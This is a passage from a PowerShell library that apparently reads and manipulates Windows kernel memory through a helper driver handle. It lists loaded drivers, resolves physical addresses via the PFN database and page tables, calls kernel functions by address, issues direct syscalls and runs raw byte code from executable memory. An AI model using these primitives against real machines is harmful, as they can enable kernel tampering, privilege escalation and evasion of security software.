        # _KLDR_DATA_TABLE_ENTRY (64-bit, 0xa0 = 160 bytes)
        $moduleRaw = Invoke-VARead -Handle $Handle -VA $currentEntry -BlockSize 160
        if ($null -eq $moduleRaw -or $moduleRaw.Length -lt 160) {
            Write-Warning "[Get-KernelDriverList] Failed to read full 0xa0 KLDR_DATA_TABLE_ENTRY at 0x$($currentEntry.ToString('X'))."
            break
        }

        $ObjPtr = Set-IntPtr -Data $moduleRaw
        try {
            $KldObj = [Marshal]::PtrToStructure(
                $ObjPtr,
                [Type][KldrDataTableEntry]
            )
        }
        finally {
            Release-IntPtr -handle $ObjPtr -Method NtHandle
        }

        if ($KldObj.BaseDllNameBuffer -ne 0L -and $KldObj.BaseDllNameLength -gt 0) {
            $nameRaw = Invoke-VARead -Handle $Handle -VA $KldObj.BaseDllNameBuffer -BlockSize $KldObj.BaseDllNameLength
            if ($null -ne $nameRaw -and $nameRaw.Length -ge $KldObj.BaseDllNameLength) {
                $currentDriverName = [System.Text.Encoding]::Unicode.GetString($nameRaw, 0, $KldObj.BaseDllNameLength)

                if ([string]::IsNullOrEmpty($DriverName) -or ($currentDriverName -ieq $DriverName)) {
                    $fullPath = $null
                    if ($KldObj.FullDllNameBuffer -ne 0L -and $KldObj.FullDllNameLength -gt 0) {
                        $fullRaw = Invoke-VARead -Handle $Handle -VA $KldObj.FullDllNameBuffer -BlockSize $KldObj.FullDllNameLength
                        if ($null -ne $fullRaw -and $fullRaw.Length -ge $KldObj.FullDllNameLength) {
                            $fullPath = [System.Text.Encoding]::Unicode.GetString($fullRaw, 0, $KldObj.FullDllNameLength)
                        }
                    }

                    $imgSizeInt64 = [Int64]$KldObj.SizeOfImage
                    $results.Add([PSCustomObject]@{
                        Source       = 'DriverList'
                        Name         = $currentDriverName
                        FullPath     = $fullPath
                        ImageBase    = $KldObj.DllBase
                        ImageEnd     = $KldObj.DllBase + $imgSizeInt64
                        ImageSize    = $imgSizeInt64
                        EntryPoint   = $KldObj.EntryPoint
                        EntryAddress = $currentEntry
                        RawEntry     = $KldObj
                    })
                }
            }
        }

        # Advance to next entry in PsLoadedModuleList
        if ($null -eq $KldObj -or $KldObj.Flink -eq 0L) {
            break
        }
        $currentEntry = $KldObj.Flink
    }

    return $results.ToArray()
}
function Resolve-KernelPhysicalAddress {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]
        [IntPtr]$Handle = [IntPtr]::Zero,

        [Parameter(Mandatory = $true)]
        [Int64]$TargetVA = 0L,

        [Parameter(Mandatory = $false)]
        [ValidateSet('Fast', 'Kernel')]
        [string]$Mode = 'Fast',

        [Parameter(Mandatory = $false)]
        [switch]$Log
    )

    $ownsHandle = $false
    $hFile      = $Handle

    if ($hFile -eq [IntPtr]::Zero) {
        $hFile = Get-DriverHandle -FileName KernelHelper
        Assert-KernelHandle -Handle $hFile
        $ownsHandle = $true
    }

    try {
        $ntMod  = Get-KernelModuleInfo -Handle $hFile -ModuleName 'ntoskrnl.exe'
        $ntBase = [Int64]$ntMod.ImageBase

        if ($TargetVA -eq 0L) {
            $TargetVA = $ntBase
        }

        $miSysPartRva = Resolve-SymbolRva -FunctionName 'MiSystemPartition'
        $idPfnRva     = Resolve-SymbolRva -FunctionName 'MiIdentifyPfn'

        $miSysPartAddr = if ($miSysPartRva -and [Int64]$miSysPartRva -ne 0L) { $ntBase + [Int64]$miSysPartRva } else { 0L }
        $idPfnAddr     = if ($idPfnRva     -and [Int64]$idPfnRva     -ne 0L) { $ntBase + [Int64]$idPfnRva     } else { 0L }

        if ($miSysPartAddr -eq 0L -or $idPfnAddr -eq 0L) {
            Write-Warning "[Resolve-KernelPhysicalAddress] Failed to resolve MiSystemPartition or MiIdentifyPfn."
            return $null
        }

        $pfnDbBase = [Int64]0
        try {
            $pfnDbSymRva = Resolve-SymbolRva -FunctionName 'MmPfnDatabase' -ErrorAction Stop
            if ($pfnDbSymRva -and [Int64]$pfnDbSymRva -ne 0L) {
                $pfnDbBase = Invoke-VARead -Handle $hFile -VA ($ntBase + [Int64]$pfnDbSymRva) -AsLong
            }
        }
        catch {
            $pfnDbBase = 0L
        }

        $targetPage = $TargetVA -band ([Int64]-bnot 0xFFF)
        $offset     = $TargetVA -band 0xFFF

        $runBlockPtrBuf = Invoke-VARead -Handle $hFile -VA ($miSysPartAddr + 0x20) -BlockSize 8
        if ($null -eq $runBlockPtrBuf -or $runBlockPtrBuf.Length -lt 8) {
            if ($Log) { Write-Warning "Failed to read page-run block pointer at MiSystemPartition + 0x20." }
            return $null
        }

        $runBlockVa = [Int64][BitConverter]::ToInt64($runBlockPtrBuf, 0)
        if ($runBlockVa -eq 0L) {
            if ($Log) { Write-Warning "Page-run block pointer is NULL." }
            return $null
        }

        $headerBuf = Invoke-VARead -Handle $hFile -VA $runBlockVa -BlockSize 0x10
        if ($null -eq $headerBuf -or $headerBuf.Length -lt 0x10) {
            if ($Log) { Write-Warning "Failed to read _PHYSICAL_MEMORY_DESCRIPTOR header." }
            return $null
        }

        # _PHYSICAL_MEMORY_DESCRIPTOR:
        #   +0x00 : ULONG     NumberOfRuns  (4 bytes, followed by 4 bytes alignment)
        #   +0x08 : ULONGLONG NumberOfPages (8 bytes)
        #   +0x10 : _PHYSICAL_MEMORY_RUN Run[1]
        $runCount      = [UInt32][BitConverter]::ToUInt32($headerBuf, 0)
        $totalPages    = [UInt64][BitConverter]::ToUInt64($headerBuf, 8)
        $entriesBaseVa = $runBlockVa + 0x10
        $ranges        = @()

        if ($Log) {
            Write-Host ("ntBase        : 0x{0:X16}" -f $ntBase)
            Write-Host ("TargetVA      : 0x{0:X16} (targetPage=0x{1:X16}, offset=0x{2:X3})" -f $TargetVA, $targetPage, $offset)
            Write-Host ("miSysPartAddr : 0x{0:X16}" -f $miSysPartAddr)
            Write-Host ("idPfnAddr     : 0x{0:X16}" -f $idPfnAddr)
            Write-Host ("pfnDbBase     : 0x{0:X16}" -f $pfnDbBase)
            Write-Host ("runBlockVa    : 0x{0:X16} (NumberOfRuns={1}, NumberOfPages={2})" -f $runBlockVa, $runCount, $totalPages)
        }

        for ($i = 0; $i -lt $runCount; $i++) {
            $pairVa  = $entriesBaseVa + ([Int64]$i * 16L)
            $pairBuf = Invoke-VARead -Handle $hFile -VA $pairVa -BlockSize 16
            if ($null -eq $pairBuf -or $pairBuf.Length -lt 16) { break }

            # _PHYSICAL_MEMORY_RUN:
            #   +0x00 : ULONGLONG BasePage  (8 bytes)
            #   +0x08 : ULONGLONG PageCount (8 bytes)
            $startPfn = [Int64][BitConverter]::ToUInt64($pairBuf, 0)
            $pfnCount = [Int64][BitConverter]::ToUInt64($pairBuf, 8)
            if ($pfnCount -le 0L) { continue }

            $endPfn    = $startPfn + $pfnCount - 1L
            $baseBytes = $startPfn -shl 12
            $sizeBytes = $pfnCount -shl 12

            $ranges += ,([PSCustomObject]@{
                Index     = [Int64]$i
                BaseBytes = $baseBytes
                SizeBytes = $sizeBytes
                BasePfn   = $startPfn
                PfnCount  = $pfnCount
                EndPfn    = $endPfn
            })

            if ($Log) {
                Write-Host ("  [Range {0:D2}] Base=0x{1:X16} Size=0x{2:X16} | StartPfn=0x{3:X} ({3}) .. EndPfn=0x{4:X} ({4}) | Count=0x{5:X} ({5})" -f `
                    $i, $baseBytes, $sizeBytes, $startPfn, $endPfn, $pfnCount)
            }
        }

        if ($Log) {
            $termVa = $entriesBaseVa + ($runCount * 16L)
            Write-Host ("  [Range {0:D2}] Terminator @ 0x{1:X16}: Base=0x0000000000000000, Size=0x0000000000000000" -f $runCount, $termVa)
            Write-Host ("Total physical ranges read: {0}" -f $ranges.Count)
            Write-Host ""
        }

        #region Blocks
$resolveU4FlagMask = {
    param(
        [Int64]$IdPfnAddr,
        [int]$MaxScanBytes = 0x200,
        [int]$OsBuild = [System.Environment]::OSVersion.Version.Build
    )

    function Test-HasBitwiseContext {
        param(
            [byte[]]$Buf,
            [int]$StartAfter,
            [int]$Window = 20
        )
        $end = [Math]::Min($Buf.Length - 2, $StartAfter + $Window)
        for ($j = [Math]::Max(0, $StartAfter); $j -lt $end; $j++) {
            $b0 = $Buf[$j]
            $b1 = $Buf[$j + 1]
            if (($b0 -in 0x48, 0x49, 0x4C) -and ($b1 -in 0x85, 0x23)) {
                return $true
            }
            if ($b0 -eq 0x0F -and $b1 -eq 0xBA -and (($j + 2) -lt $Buf.Length) -and (($Buf[$j + 2] -band 0xF8) -eq 0xE0)) {
                return $true
            }
        }
        return $false
    }

    if ($IdPfnAddr -ne 0L) {
        $rawBuf = Invoke-VARead -Handle $hFile -VA $IdPfnAddr -BlockSize $MaxScanBytes
        if ($null -ne $rawBuf -and $rawBuf.Length -ge 4) {
            [byte[]]$bytes = $rawBuf
            $scanLen = [Math]::Min($bytes.Length - 4, $MaxScanBytes)

            for ($i = 0; $i -lt $scanLen; $i++) {
                # Pattern A: [REX] 0F BA E0..E7 <imm8> (e.g. 48 0F BA E0 28 on Windows 11)
                if ($bytes[$i] -eq 0x0F -and $bytes[$i + 1] -eq 0xBA -and (($bytes[$i + 2] -band 0xF8) -eq 0xE0)) {
                    $bitIndex = [int]$bytes[$i + 3]
                    $instStart = if ($i -gt 0 -and ($bytes[$i - 1] -band 0xF0) -eq 0x40) { $i - 1 } else { $i }
                    $instLen = ($i + 4) - $instStart

                    if ($bitIndex -ge 32 -and $bitIndex -le 48) {
                        $mask = ([Int64]1 -shl $bitIndex)
                        return [PSCustomObject]@{
                            FlagMask  = $mask
                            BitIndex  = $bitIndex
                            OffsetHex = ('0x{0:X}' -f $instStart)
                            Source    = ('Pattern: bt imm8 at 0x{0:X} (bit {1})' -f $instStart, $bitIndex)
                        }
                    }
                    $i += [Math]::Max(0, $instLen - 1)
                    continue
                }

                # Pattern B: mov reg64, imm64 (48..4F B8..BF <8-byte imm64>) with bitwise context (e.g. 0x1000000000 on Windows 10)
                if (($i + 9) -lt $bytes.Length -and (($bytes[$i] -band 0xF8) -eq 0x48) -and (($bytes[$i + 1] -band 0xF8) -eq 0xB8)) {
                    $imm64 = [System.BitConverter]::ToUInt64($bytes, $i + 2)
                    if ($imm64 -ge 0x100000000L -and (($imm64 -band ($imm64 - 1L)) -eq 0L)) {
                        $bitIndex = [int][Math]::Log([double]$imm64, 2)
                        if ($bitIndex -ge 32 -and $bitIndex -le 48 -and (Test-HasBitwiseContext -Buf $bytes -StartAfter ($i + 10) -Window 20)) {
                            return [PSCustomObject]@{
                                FlagMask  = [Int64]$imm64
                                BitIndex  = $bitIndex
                                OffsetHex = ('0x{0:X}' -f $i)
                                Source    = ('Pattern: mov imm64 at 0x{0:X} (bit {1})' -f $i, $bitIndex)
                            }
                        }
                    }
                }
            }
        }
    }

    $fallbackMask = if ($OsBuild -ge 22000) { [Int64]0x10000000000 } else { [Int64]0x1000000000 }
    $fallbackBit  = if ($OsBuild -ge 22000) { 40 } else { 36 }

    return [PSCustomObject]@{
        FlagMask  = $fallbackMask
        BitIndex  = $fallbackBit
        OffsetHex = '-'
        Source    = ("BuildFallback (Build={0})" -f $OsBuild)
    }
}
$kernelMatcher = {
    param($hFile, $idPfnAddr, $outSlotPtr, $pfnEntryVa, $pfn, $offset, $targetPage, [bool]$Log)

    [Marshal]::WriteInt64($outSlotPtr, 0,  0L)
    [Marshal]::WriteInt64($outSlotPtr, 8,  0L)
    [Marshal]::WriteInt64($outSlotPtr, 16, 0L)

    [void](Invoke-KernelFunctionAtVa `
        -Handle $hFile `
        -FunctionVA $idPfnAddr `
        -Args @($pfnEntryVa, $outSlotPtr.ToInt64()))

    $entryVaResult = [Marshal]::ReadInt64($outSlotPtr, 16)
    if ($entryVaResult -eq $targetPage) {
        $pa = ($pfn -shl 12) + $offset
        if ($Log) {
            Write-Host ("  [MATCH] PFN=0x{0:X} ({0}) | EntryVA=0x{1:X16} | out[2]=0x{2:X16} | PA=0x{3:X16}" -f `
                $pfn, $pfnEntryVa, $entryVaResult, $pa)
        }
        return $pa
    }

    return $null
}
        #endregion

        $outSlotPtr = Set-IntPtr -Size 24 -TypeSize ([Int64], [Int64], [Int64]) -Values (0L, 0L, 0L)
        $foundPa    = $null
        $scanned    = 0L

        $pageMask   = [Int64]-bnot 0xFFF
        $highBit63  = [Int64]0x8000000000000000

        $osBuild  = [System.Environment]::OSVersion.Version.Build
        $u4Info   = & $resolveU4FlagMask -IdPfnAddr $idPfnAddr -OsBuild $osBuild

        if ($null -ne $u4Info -and $null -ne $u4Info.FlagMask -and $u4Info.FlagMask -ne 0L) {
            $flagMask = [Int64]$u4Info.FlagMask
        }
        else {
            # Fail-safe fallback when pattern detection is unavailable or inconclusive
            $flagMask = if ($osBuild -ge 22000) {
                # Win11 builds >= 22000 (bit 40)
                # ( (*((_QWORD *)&v70 + 1) & 0x10000000000i64) != 0 )
                [Int64]0x10000000000
            }
            else {
                # Builds < 22000 (bit 36)
                # if ( (v12 & 0x1000000000i64) == 0 )
                [Int64]0x1000000000
            }
        }

        try {
            [int]$pfnSize   = 48
            [int]$slabMax   = 1 * 1024 * 1024
            [int]$pfnsPer   = [Math]::Floor($slabMax / $pfnSize)

            foreach ($r in $ranges) {
                if ($Log) {
                    Write-Host ("Scanning Range[{0:D2}]: StartPfn=0x{1:X}, Count=0x{2:X}..." -f $r.Index, $r.BasePfn, $r.PfnCount)
                }

                for ([Int64]$p = 0; $p -lt $r.PfnCount; $p += $pfnsPer) {

                    [Int64]$pfn0  = $r.BasePfn + $p
                    [int]$count   = [Math]::Min($pfnsPer, $r.PfnCount - $p)
                    [int]$reqSize = $count * $pfnSize

                    [Int64]$baseVa = if ($pfnDbBase -ne 0L) {
                        $pfnDbBase + (48L * $pfn0)
                    } else {
                        (48L * $pfn0) - [Int64]0x58000000000
                    }

                    if ($Mode -eq 'Kernel') {
                        # Kernel mode: must call MiIdentifyPfn per entry - no batching
                        for ([int]$s = 0; $s -lt $count; $s++) {
                            [Int64]$pfn = $pfn0 + $s
                            [Int64]$pfnEntryVa = $baseVa + ($s * 48)
                            $scanned++
                            $matchPa = & $kernelMatcher $hFile $idPfnAddr $outSlotPtr $pfnEntryVa $pfn $offset $targetPage ([bool]$Log)
                            if ($null -ne $matchPa) { $foundPa = $matchPa; break }
                        }
                        if ($null -ne $foundPa) { break }
                        continue
                    }

                    # Fast mode: bulk read the slab
                    [byte[]]$slabBuf = Invoke-VARead -Handle $hFile -VA $baseVa -BlockSize $reqSize
                    if ($null -eq $slabBuf -or $slabBuf.Length -lt $pfnSize) { continue }

                    [int]$actual = [Math]::Floor($slabBuf.Length / $pfnSize)

                    for ([int]$s = 0; $s -lt $actual; $s++) {
                        [int]$off = $s * $pfnSize

                        [Int64]$pteLong = [BitConverter]::ToInt64($slabBuf, $off + 0x08)
                        if ($pteLong -eq 0L) { $scanned++; continue }

                        [Int64]$u4 = [BitConverter]::ToInt64($slabBuf, $off + 0x28)
                        if (($u4 -band $flagMask) -ne 0L) { $scanned++; continue }

                        [Int64]$directVa  = $pteLong -band $pageMask
                        [Int64]$candidate = if ($pteLong -lt 0L) { $pteLong } else { $pteLong -bor $highBit63 }
                        [Int64]$pageVa    = (($candidate -shl 25) -shr 16) -band $pageMask

                        $scanned++

                        if ($pageVa -eq $targetPage -or $directVa -eq $targetPage) {
                            [Int64]$pfn        = $pfn0 + $s
                            [Int64]$pfnEntryVa = $baseVa + $off
                            $foundPa = ($pfn -shl 12) + $offset
                            if ($Log) {
                                [byte]$e1Byte = $slabBuf[$off + 0x22]
                                Write-Host ("  [MATCH] PFN=0x{0:X} ({0}) | e1=0x{1:X2} | EntryVA=0x{2:X16} | PageVA=0x{3:X16} | PA=0x{4:X16}" -f `
                                    $pfn, $e1Byte, $pfnEntryVa, $pageVa, $foundPa)
                            }
                            break
                        }
                    }

                    # advance scanned count for any entries we didn't reach (short read)
                    if ($actual -lt $count -and $null -eq $foundPa) {
                        $scanned += ($count - $actual)
                    }

                    if ($null -ne $foundPa) { break }
                }
                if ($null -ne $foundPa) { break }
            }
        }
        finally {
            Set-IntPtr -hHandle $outSlotPtr -Release
        }

        if ($Log) {
            Write-Host ""
            Write-Host ("Total PFNs scanned: {0}" -f $scanned)
        }

        return $foundPa
    }
    finally {
        if ($ownsHandle) {
            Release-IntPtr -handle $hFile -Method NtHandle
        }
    }
}
function Resolve-VaToPa {
    param(
        [Parameter(Mandatory = $true)]
        [IntPtr]$Handle,
        [Parameter(Mandatory = $true)]
        [Int64]$Va,
        [switch]$Log
    )

    # MmGetPhysicalAddress
    # MiGetPhysicalAddress 
    # MiFillPteHierarchy
    # MI_READ_PTE_LOCK_FREE
    # MiGetSystemRegionType

    # Cache PteBase across calls
    if (-not $script:_pteBase) {
        $ntMod  = Get-KernelModuleInfo -Handle $Handle -ModuleName 'ntoskrnl.exe'
        $PteRva = Resolve-SymbolRva -FunctionName 'MmPteBase'
        $script:_pteBase = Invoke-VARead -Handle $Handle -VA ($ntMod.ImageBase + $PteRva) -AsLong
    }

    [Int64]$pteBase = $script:_pteBase
    [Int64]$mask    = 0x7FFFFFFFF8

    [Int64]$pteVa = $pteBase + (($Va    -shr 9) -band $mask)
    [Int64]$pdeVa = $pteBase + (($pteVa -shr 9) -band $mask)
    [Int64]$ppeVa = $pteBase + (($pdeVa -shr 9) -band $mask)
    [Int64]$pxeVa = $pteBase + (($ppeVa -shr 9) -band $mask)

    if ($Log) {
        Write-Host ("PteBase : 0x{0:X16}" -f $pteBase)
        Write-Host ("Mask    : 0x{0:X16}" -f $mask)
        Write-Host ("VA      : 0x{0:X16}" -f $Va)
        Write-Host ("PXE     : 0x{0:X16}" -f $pxeVa)
        Write-Host ("PPE     : 0x{0:X16}" -f $ppeVa)
        Write-Host ("PDE     : 0x{0:X16}" -f $pdeVa)
        Write-Host ("PTE     : 0x{0:X16}" -f $pteVa)
    }

    $levels = @(
        @{ Name = 'PXE'; Addr = $pxeVa }
        @{ Name = 'PPE'; Addr = $ppeVa }
        @{ Name = 'PDE'; Addr = $pdeVa }
    )

    foreach ($lvl in $levels) {
        if ($lvl.Addr -ge 0L) {
            if ($Log) { Write-Warning ("[{0}] Non-kernel VA 0x{1:X16}" -f $lvl.Name, $lvl.Addr) }
            return $null
        }

        $bytes = Invoke-VARead -Handle $Handle -VA $lvl.Addr -BlockSize 8
        if ($null -eq $bytes -or $bytes.Length -lt 8) {
            if ($Log) { Write-Warning ("[{0}] Invoke-VARead failed at 0x{1:X16}" -f $lvl.Name, $lvl.Addr) }
            return $null
        }

        $val = [BitConverter]::ToInt64($bytes, 0)
        if ($Log) {
            Write-Host ("[{0}] Val = 0x{1:X16} (P={2}, PS={3})" -f $lvl.Name, $val, (($val -band 1L) -ne 0L), (($val -band 0x80L) -ne 0L))
        }

        if (($val -band 1L) -eq 0L) {
            if ($Log) { Write-Warning ("[{0}] Not present at 0x{1:X16}" -f $lvl.Name, $lvl.Addr) }
            return $null
        }

        if ($lvl.Name -in @('PPE', 'PDE') -and (($val -band 0x80L) -ne 0L)) {
            $pageShift = if ($lvl.Name -eq 'PPE') { 30 } else { 21 }
            $pageMask  = ([Int64]1 -shl $pageShift) - 1L
            $pfn       = ($val -shr 12) -band [Int64]0xFFFFFFFFF
            $paLarge   = (($pfn -shl 12) -band (-bnot $pageMask)) -bor ($Va -band $pageMask)
            if ($Log) { Write-Host ("[{0}] Large page hit -> PA: 0x{1:X16}" -f $lvl.Name, $paLarge) }
            return $paLarge
        }
    }

    if ($pteVa -ge 0L) {
        if ($Log) { Write-Warning ("[PTE] Non-kernel VA 0x{0:X16}" -f $pteVa) }
        return $null
    }

    $pteBytes = Invoke-VARead -Handle $Handle -VA $pteVa -BlockSize 8
    if ($null -eq $pteBytes -or $pteBytes.Length -lt 8) {
        if ($Log) { Write-Warning ("[PTE] Invoke-VARead failed at 0x{0:X16}" -f $pteVa) }
        return $null
    }

    $pteVal = [BitConverter]::ToInt64($pteBytes, 0)
    if ($Log) {
        Write-Host ("[PTE] Val = 0x{0:X16} (P={1})" -f $pteVal, (($pteVal -band 1L) -ne 0L))
    }

    if (($pteVal -band 1L) -eq 0L) {
        if ($Log) { Write-Warning ("[PTE] Not present at 0x{0:X16}" -f $pteVa) }
        return $null
    }

    [Int64]$pfn = ($pteVal -shr 12) -band [Int64]0xFFFFFFFFF
    [Int64]$pa  = ($pfn -shl 12) -bor ($Va -band [Int64]0xFFF)
    if ($Log) { Write-Host ("[PA ] Resolved: 0x{0:X16}" -f $pa) }
    return $pa
}
function Resolve-VaToModule {
    param(
        [Parameter(Mandatory)][Int64]$VA,
        [Parameter(Mandatory)]$Modules
    )
    foreach ($m in $Modules) {
        if ($VA -ge $m.ImageBase -and $VA -lt $m.ImageEnd) {
            return $m.Name
        }
    }
    return "Unknown"
}
function Invoke-NtCall {
    [CmdletBinding(DefaultParameterSetName = 'Dll')]
    param(
        # Dll path
        [Parameter(ParameterSetName = 'Dll')]
        [string]$Dll = 'ntdll.dll',
        [Parameter(ParameterSetName = 'Dll')]
        [string]$Function,
        [Parameter(ParameterSetName = 'Dll')]
        [Int64]$Sub = -1,
        [Parameter(ParameterSetName = 'Dll')]
        [Int64]$Rva = -1,
        [Parameter(ParameterSetName = 'Dll')]
        [Int64]$ImageBase = 0x180000000,

        # Syscall path
        [Parameter(Mandatory, ParameterSetName = 'SysName')]
        [string]$Name,
        [Parameter(Mandatory, ParameterSetName = 'SysID')]
        [Int32]$ID = -1,
        
        # Shellcode path
        [Parameter(Mandatory, ParameterSetName = 'ShellCode')]
        [byte[]]$Code,
        
        # Shared
        [Int64[]]$Values = @(),
        [ValidateSet('Int8','Int32','Int64','Intptr')]
        [string]$Return = 'Int64'
    )

    try {
        $Module = [AppDomain]::CurrentDomain.GetAssemblies() | ? { $_.ManifestModule.ScopeName -eq "NtApi" } | select -Last 1
        $NTApi = $Module.GetTypes()[0]
    }
    catch {
        $Module = [AppDomain]::CurrentDomain.DefineDynamicAssembly("null", 1).DefineDynamicModule("NtApi", $False).DefineType("null")
        @(
            @('null','null',[int],@()),
            @('LdrGetDllHandle',        'ntdll.dll',[int],@([IntPtr],[IntPtr],[IntPtr],[IntPtr].MakeByRefType())),
            @('LdrGetProcedureAddress', 'ntdll.dll',[int],@([IntPtr],[IntPtr],[UInt32],[IntPtr].MakeByRefType())),
            @('LdrLoadDll',             'ntdll.dll', [int], @([IntPtr],[IntPtr],[IntPtr],[IntPtr].MakeByRefType())),
            @('RtlCreateUnicodeString', 'ntdll.dll', [byte], @([IntPtr],[IntPtr])),
            @('RtlFreeUnicodeString',   'ntdll.dll', [Void],  @([IntPtr]))
        ) | % {
            $Module.DefinePInvokeMethod(($_[0]),($_[1]),22,1,[Type]($_[2]),[Type[]]($_[3]),1,3).SetImplementationFlags(128)
        }
        $NTApi = $Module.CreateType()
    }

    if (-not ([PSTypeName]'NtH').Type) {
        Add-Type @'
using System;
using System.Runtime.InteropServices;
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long NtF0();
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long NtF1(long a);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long NtF2(long a,long b);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long NtF3(long a,long b,long c);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long NtF4(long a,long b,long c,long d);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long NtF5(long a,long b,long c,long d,long e);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long NtF6(long a,long b,long c,long d,long e,long f);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long NtF7(long a,long b,long c,long d,long e,long f,long g);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long NtF8(long a,long b,long c,long d,long e,long f,long g,long h);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long NtF9(long a,long b,long c,long d,long e,long f,long g,long h,long i);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long NtF10(long a,long b,long c,long d,long e,long f,long g,long h,long i,long j);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long NtF11(long a,long b,long c,long d,long e,long f,long g,long h,long i,long j,long k);
[UnmanagedFunctionPointer(CallingConvention.StdCall)] public delegate long NtF12(long a,long b,long c,long d,long e,long f,long g,long h,long i,long j,long k,long l);
public static class NtH {}
'@
    }

    $n = $Values.Length
    if ($n -gt 12) { throw "Max 12 params, got $n" }

    if (![string]::IsNullOrEmpty($Name)) {
      $ID = Get-SyscallMap -Filter $Name
      if ($ID -lt 0) {
        throw "No syscall found for '$Name'." 
      }
    }

    if ($ID -ge 0) {
        $sysBytes = [BitConverter]::GetBytes([Int32]$ID)
        $Code = [byte[]]@(
            0x4C, 0x8B, 0xD1,                                           # mov r10, rcx
            0xB8,                                                       # mov eax, ...
            $sysBytes[0], $sysBytes[1], $sysBytes[2], $sysBytes[3],     # imm32 (little-endian)
            0x0F, 0x05,                                                 # syscall
            0xC3                                                        # ret
        )
    }

    # -- ShellCode path: VirtualAlloc RWX -> copy -> delegate -> VirtualFree --
    if ($Code -and $Code.Length -gt 0) {

        $mem = [IntPtr]::Zero
        try {
            # MEM_COMMIT|MEM_RESERVE (0x3000), PAGE_EXECUTE_READWRITE (0x40)
            $mem = $KHNtApi::VirtualAlloc(
                [IntPtr]::Zero,
                [IntPtr]::new($Code.Length),
                [UInt32]0x3000,
                [UInt32]0x40
            )
            if ($mem -eq [IntPtr]::Zero) {
                throw "VirtualAlloc failed (size=$($Code.Length))"
            }

            [Marshal]::Copy($Code, 0, $mem, $Code.Length)

            $d = [Marshal]::GetDelegateForFunctionPointer(
                $mem,
                @([NtF0],[NtF1],[NtF2],[NtF3],[NtF4],[NtF5],[NtF6],
                  [NtF7],[NtF8],[NtF9],[NtF10],[NtF11],[NtF12])[$n]
            )

            $r = switch ($n) {
                0  { $d.Invoke() }
                1  { $d.Invoke($Values[0]) }
                2  { $d.Invoke($Values[0],$Values[1]) }
                3  { $d.Invoke($Values[0],$Values[1],$Values[2]) }
                4  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3]) }
                5  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4]) }
                6  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5]) }
                7  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6]) }
                8  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7]) }
                9  { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7],$Values[8]) }
                10 { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7],$Values[8],$Values[9]) }
                11 { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7],$Values[8],$Values[9],$Values[10]) }
                12 { $d.Invoke($Values[0],$Values[1],$Values[2],$Values[3],$Values[4],$Values[5],$Values[6],$Values[7],$Values[8],$Values[9],$Values[10],$Values[11]) }
            }

            return $(switch ($Return) {
                'Int8'   { [Byte]($r -band 0xFF) }
                'Int32'  { [BitConverter]::ToInt32([BitConverter]::GetBytes([Int64]($r -band 0xFFFFFFFF)), 0) }
                'Int64'  { $r }
                'Intptr' { [Intptr]$r }
            })
        }
        finally {
            if ($mem -ne [IntPtr]::Zero) {
                [void]$KHNtApi::VirtualFree($mem, [IntPtr]::Zero, [UInt32]0x8000)
            }
        }
    }

    # -- DLL path: resolve export -> delegate -> invoke --
    if (-not $Function -and $Rva -lt 0 -and $Sub -lt 0) {
        throw "Provide -Function, -Rva, -Sub, or -Code."
    }

    $hr = 0
    $bp = [IntPtr]::Zero
    $us = [IntPtr]::Zero
    $base = [IntPtr]::Zero

    try {
        $raw = [Text.Encoding]::Unicode.GetBytes($Dll)
        $buf = New-Object byte[] ($raw.Length + 2)
        [Array]::Copy($raw, $buf, $raw.Length)

        $bp = Set-IntPtr -Data $buf
        $us = Set-IntPtr -Size 16 -TypeSize ([Int64],[Int64]) -Values (0L, 0L)
        $hr = $ntApi::RtlCreateUnicodeString($us, $bp)
        if ($hr -ne 0) {
            [void]$NTApi::LdrGetDllHandle([IntPtr]::Zero,[IntPtr]::Zero,$us,[ref]$base)
        }
    }
    finally {
        if ($hr -ne 0 -and $us -ne [IntPtr]::Zero) {
            $ntApi::RtlFreeUnicodeString($us)
        }
        Release-IntPtr -handle $bp -Method NtHandle
        Release-IntPtr -handle $us -Method NtHandle
    }

    $hr       = 0
    $us       = [IntPtr]::Zero
    $strPtr   = [IntPtr]::Zero
    $FlagsPtr = [IntPtr]::Zero

    if ($base -eq [IntPtr]::Zero) {

        $hr = 0
        $us = [IntPtr]::Zero
        $strPtr = [IntPtr]::Zero

        # System32 Search, Case flag
        $Flags = (0x00000800 -band 0x7f08) -bor 1 # 0x0801 (2049)

        try {
            $raw = [Text.Encoding]::Unicode.GetBytes($Dll)
            $buf = New-Object byte[] ($raw.Length + 2)
            [Array]::Copy($raw, $buf, $raw.Length)

            $strPtr = Set-IntPtr -Data $buf
            $us = Set-IntPtr -Size 16 -TypeSize ([Int64],[Int64]) -Values (0L, 0L)
            $hr = $ntApi::RtlCreateUnicodeString($us, $strPtr)
            if ($hr -eq 0) {
                throw "RtlCreateUnicodeString failed for '$Dll'."
            }

            $FilePath = [IntPtr]::new($Flags)
            $status = $ntApi::LdrLoadDll($FilePath, [IntPtr]::Zero, $us, [ref]$base)
            if ($status -lt 0) {
                throw ("LdrLoadDll failed for '$Dll' with NTSTATUS 0x{0:X8}" -f ($status -band 0xFFFFFFFF))
            }
